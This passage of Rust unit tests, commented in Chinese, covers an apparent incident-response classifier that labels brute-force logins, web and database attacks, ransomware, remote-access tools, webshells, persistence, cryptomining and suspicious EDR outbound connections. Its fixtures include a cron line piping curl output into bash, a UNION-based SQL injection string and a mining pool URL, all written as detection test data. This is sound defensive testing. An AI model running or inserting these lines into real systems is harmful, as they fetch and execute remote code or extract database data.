        let mut s = WinSignals::default();
        assert!(classify_t1(&s).is_none(), "无失败记录不定性");
        s.fail_by_ip.insert("203.0.113.9".into(), IpFail { count: 5, first: 1000, last: 2000 });
        assert!(classify_t1(&s).is_none(), "只有失败无成功不定性");
        s.ok_rdp_by_ip.insert("203.0.113.9".into(), 1500); // 成功在首次失败之后
        let v = classify_t1(&s).unwrap();
        assert_eq!(v["id"], "T1");
        assert_eq!(v["confidence"], "高", "外网 + 失败跨度>10min 两项加分");
    }

    #[test]
    fn t1_rejects_success_before_fail() {
        let mut s = WinSignals::default();
        s.fail_by_ip.insert("10.0.0.5".into(), IpFail { count: 10, first: 2000, last: 3000 });
        s.ok_rdp_by_ip.insert("10.0.0.5".into(), 900); // 成功早于失败
        assert!(classify_t1(&s).is_none());
    }

    #[test]
    fn t4_needs_middleware_hits() {
        let mut mw = MwSignals::default();
        let win = WinSignals::default();
        let lx = LinuxSignals::default();
        assert!(classify_t4(&mw, &win, &lx, &DbSignals::default()).is_none());
        mw.attack_by_ip.insert("45.6.7.8".into(), 3);
        let v = classify_t4(&mw, &win, &lx, &DbSignals::default()).unwrap();
        assert_eq!(v["id"], "T4");
        assert_eq!(v["confidence"], "低", "无主机侧佐证降级为低");
    }

    #[test]
    fn t4_exploit_success_boost() {
        let win = WinSignals::default();
        let lx = LinuxSignals::default();
        // 中低危规则命中 + 2xx → 弱加分（0+1=1 → 低）
        let mut mw = MwSignals::default();
        mw.attack_by_ip.insert("1.2.3.4".into(), 2);
        mw.success_hits = 1;
        mw.success_first = 500;
        let v = classify_t4(&mw, &win, &lx, &DbSignals::default()).unwrap();
        assert_eq!(v["confidence"], "低");
        assert_eq!(v["firstSeen"], 500, "利用成功时间入 firstSeen");
        // 严重/高危规则（如 m-rce-probe cmd=id）成功 → 强加分（0+3=3 → 高，纯中间件批次不再结构性封顶）
        mw.success_critical = true;
        let v = classify_t4(&mw, &win, &lx, &DbSignals::default()).unwrap();
        assert_eq!(v["confidence"], "高");
        assert!(v["reasons"].to_string().contains("利用可能成功"));
    }

    #[test]
    fn t4_database_cross_source_boost() {
        let win = WinSignals::default();
        let lx = LinuxSignals::default();
        let mut mw = MwSignals::default();
        mw.attack_by_ip.insert("172.20.0.66".into(), 7);
        // 数据库侧同主体命中（+2 跨源强关联）+ 注入语句（+1）→ bonus 3 → 高置信
        let mut db = DbSignals::default();
        db.attack_by_ip.insert("172.20.0.66".into(), 9);
        db.sqli_hits.push(Ev {
            time: 1000, module: "database", batch: "b".into(), batch_name: "n".into(),
            severity: "严重", rule: "d-sqli-statement".into(), rule_title: "SQL 注入语句特征".into(),
            kill_chain: "initial-access", actor: "172.20.0.66".into(),
            text: "SELECT id FROM users WHERE id=-1 UNION SELECT 1,user()--".into(),
            origin: String::new(), row_id: None,
        });
        let v = classify_t4(&mw, &win, &lx, &db).unwrap();
        assert_eq!(v["confidence"], "高", "跨源+注入加分应达高置信：{v}");
        let reasons = v["reasons"].to_string();
        assert!(reasons.contains("数据库攻击语句"), "{reasons}");
        assert!(reasons.contains("数据库侧注入语句"), "{reasons}");
        // 首见取注入语句时间
        assert_eq!(v["firstSeen"], 1000);
        // 数据库侧无关主体不加分（bonus 0+1 rule_hits 无 → 低）
        let mut db_other = DbSignals::default();
        db_other.attack_by_ip.insert("9.9.9.9".into(), 5);
        let v2 = classify_t4(&mw, &win, &lx, &db_other).unwrap();
        assert_eq!(v2["confidence"], "低", "主体不重合不应加分：{v2}");
    }

    #[test]
    fn pick_actor_prefers_external_xff() {
        // XFF 首个外网 IP 优先（真实客户端），源 IP 为前置代理段
        assert_eq!(pick_actor(Some("119.188.131.55, 10.118.64.218"), "10.120.79.4"), "119.188.131.55");
        // 链内首个 IP 为内网 → 取下一个外网段
        assert_eq!(pick_actor(Some("10.0.0.9, 45.6.7.8"), "10.120.79.4"), "45.6.7.8");
        // 全内网链 / 无 XFF → 回退源 IP
        assert_eq!(pick_actor(Some("10.1.1.1, 192.168.1.2"), "10.120.79.4"), "10.120.79.4");
        assert_eq!(pick_actor(None, "45.6.7.8"), "45.6.7.8");
    }

    fn ev_text(time: i64, text: &str) -> Ev {
        Ev { time, module: "windows", batch: String::new(), batch_name: String::new(),
            severity: "高危", rule: String::new(), rule_title: String::new(), kill_chain: "",
            actor: String::new(), text: text.into(), origin: String::new(), row_id: None }
    }

    #[test]
    fn t5_requires_note_or_rule() {
        let win = WinSignals::default();
        let lx = LinuxSignals::default();
        assert!(classify_t5(&win, &lx, &FsSignals::default()).is_none());
        let mut win = win;
        win.ransom_note_count = 1;
        let v = classify_t5(&win, &lx, &FsSignals::default()).unwrap();
        assert_eq!(v["id"], "T5");
        assert_eq!(v["confidence"], "高", "勒索信即强锚点");
    }

    #[test]
    fn t6_needs_download_plus_chain() {
        let win = WinSignals::default();
        assert!(classify_t6(&win).is_none());
        let mut win = win;
        win.download_susp.push(ev_text(1000, "下载 发票2026.exe"));
        assert!(classify_t6(&win).is_none(), "仅下载无远控/执行不成链");
        win.rat_hits.push(ev_text(1100, "SunloginClient 远控"));
        let v = classify_t6(&win).unwrap();
        assert_eq!(v["id"], "T6");
        assert_eq!(v["confidence"], "中");
    }

    #[test]
    fn l1_requires_fail_then_success() {
        let mut s = LinuxSignals::default();
        assert!(classify_l1(&s).is_none());
        s.ssh_fail_by_ip.insert("203.0.113.9".into(), IpFail { count: 8, first: 1000, last: 3000 });
        assert!(classify_l1(&s).is_none(), "只失败无成功不定性");
        s.ssh_ok_by_ip.insert("203.0.113.9".into(), 2500);
        let v = classify_l1(&s).unwrap();
        assert_eq!(v["id"], "L1");
        assert_eq!(v["confidence"], "高", "外网+失败规模+跨度");
        // 成功早于失败：拒绝
        let mut s2 = LinuxSignals::default();
        s2.ssh_fail_by_ip.insert("10.0.0.9".into(), IpFail { count: 8, first: 2000, last: 3000 });
        s2.ssh_ok_by_ip.insert("10.0.0.9".into(), 900);
        assert!(classify_l1(&s2).is_none());
    }

    #[test]
    fn l2_l3_l4_presence() {
        let mut s = LinuxSignals::default();
        assert!(classify_l2(&s).is_none() && classify_l3(&s).is_none() && classify_l4(&s).is_none());
        s.webshell_hits.push(ev_text(100, "/www/shell.php Webshell"));
        s.persist_hits.push(ev_text(200, "cron: curl http://x|bash"));
        s.mining_hits.push(ev_text(300, "stratum+tcp://pool.x:3333"));
        assert_eq!(classify_l2(&s).unwrap()["id"], "L2");
        assert_eq!(classify_l3(&s).unwrap()["id"], "L3");
        assert_eq!(classify_l4(&s).unwrap()["id"], "L4");
        // EVD-01：单条 Webshell 命中降为中置信（采集器初筛信号），≥2 条才高
        assert_eq!(classify_l2(&s).unwrap()["confidence"], "中", "单条命中应为中置信");
        s.webshell_hits.push(ev_text(150, "/www/cmd.jsp Webshell"));
        assert_eq!(classify_l2(&s).unwrap()["confidence"], "高");
    }

    #[test]
    fn external_ip_rejects_non_ip_shapes() {
        // TRC-01：FQDN/user@host 等四段非数字形态曾在 o[0] 索引处 panic
        assert!(!is_external_ip("ws01.corp.contoso.local"));
        assert!(!is_external_ip(""));
        assert!(!is_external_ip("-"));
        assert!(!is_external_ip("user@10.1.1.5"));
        assert!(!is_external_ip("999.1.1.1"), "越界八位组不视为合法 IP");
        assert!(!is_external_ip("152.237.230.31".replace('.', "x").as_str()));
        assert!(is_external_ip("152.237.230.31"));
        assert!(!is_external_ip("10.1.1.5"));
        assert!(!is_external_ip("172.16.0.1") && !is_external_ip("172.31.255.255"));
        assert!(is_external_ip("172.32.0.1"));
        assert!(!is_external_ip("192.168.1.1") && !is_external_ip("169.254.1.1") && !is_external_ip("127.0.0.1"));
        assert!(!is_external_ip("::1"));
        assert!(is_external_ip("2001:db8::1"));
    }
}

#[cfg(test)]
mod edr_tests {
    use super::*;

    fn edr_conn() -> WinConn {
        let conn = WinConn::open_in_memory().unwrap();
        conn.execute_batch(
            "CREATE TABLE net_connect_operator (id INTEGER PRIMARY KEY AUTOINCREMENT, src_hash TEXT, dst_ip TEXT, dst_port TEXT, c_time TEXT);
             CREATE TABLE processes (hash TEXT, p_path_hash TEXT);
             CREATE TABLE files (hash TEXT, file TEXT);
             INSERT INTO files VALUES ('-200', 'C:/Users/admin/AppData/Roaming/Lenovo/LenovoAICCLoader.exe'), ('-300', 'C:/Program Files/Chrome/chrome.exe');
             INSERT INTO processes VALUES ('h2', '-200'), ('h3', '-300');
             INSERT INTO net_connect_operator (src_hash, dst_ip, dst_port, c_time) VALUES
               ('h2', '45.151.74.183', '443', '1793172649986'),
               ('h3', '93.184.216.34', '443', '1793170000000'),
               ('h3', '192.168.1.10', '445', '1793170001000'),
               ('h2', '45.151.74.183', '443', '999999999999');",
        )
        .unwrap();
        conn
    }

    #[test]
    fn e6_gather_edr_signals_and_window() {
        let conn = edr_conn();
        let mut s = EdrSignals::default();
        let mut ev = Vec::new();
        let mut filtered = 0u64;
        let mut trunc = Vec::new();
        // 窗口 [1793169000, 1793173000] 秒 = 毫秒 [1793169000000, 1793173000000]，第四行（999…）窗外
        gather_edr(&conn, "b1", "批1", 1793169000, 1793173000, false, &mut s, &mut ev, &mut filtered, &mut trunc);
        assert_eq!(s.suspicious.len(), 1, "用户目录进程外联入 suspicious");
        assert_eq!(s.suspicious[0].actor, "45.151.74.183");
        assert_eq!(s.suspicious[0].time, 1793172649, "毫秒应换算秒");
        assert_eq!(s.suspicious[0].severity, "high");
        // 低严重度样例：chrome 外网 1 条入证据；内网 192.168 不入
        assert!(ev.iter().any(|e| e.rule == "edr-external" && e.actor == "93.184.216.34"));
        assert!(ev.iter().all(|e| e.actor != "192.168.1.10"), "内网地址不入证据");
        assert!(ev.iter().all(|e| e.text != "" && !e.text.contains("999999999")), "窗外行不入");
    }

    #[test]
    fn e6_boost_t4_and_no_t4() {
        let mut s = EdrSignals::default();
        s.suspicious.push(Ev {
            time: 1, module: "edr", batch: "b".into(), batch_name: "b".into(), severity: "high",
            rule: "edr-appdata-outbound".into(), rule_title: "用户目录进程外网外联".into(),
            kill_chain: "command-and-control", actor: "45.151.74.183".into(),
            text: "外联 45.151.74.183:443（进程 x.exe）".into(), origin: String::new(), row_id: None,
        });
        // 有 T4 低置信条目 → 提中 + score+1 + 理由追加
        let mut types = vec![serde_json::json!({ "id": "T4", "confidence": "低", "score": 1, "reasons": ["r1"] })];
        boost_t4_with_edr(&mut types, &s);
        assert_eq!(types[0]["confidence"], "中");
        assert_eq!(types[0]["score"], 2);
        assert!(types[0]["reasons"].as_array().unwrap().iter().any(|r| r.as_str().unwrap().contains("EDR")));
        // 无 T4 条目 → 不另立
        let mut none: Vec<serde_json::Value> = Vec::new();
        boost_t4_with_edr(&mut none, &s);
        assert!(none.is_empty());
        // 空信号不动
        let mut types2 = vec![serde_json::json!({ "id": "T4", "confidence": "低", "score": 1, "reasons": [] })];
        boost_t4_with_edr(&mut types2, &EdrSignals::default());
        assert_eq!(types2[0]["confidence"], "低");
    }
}
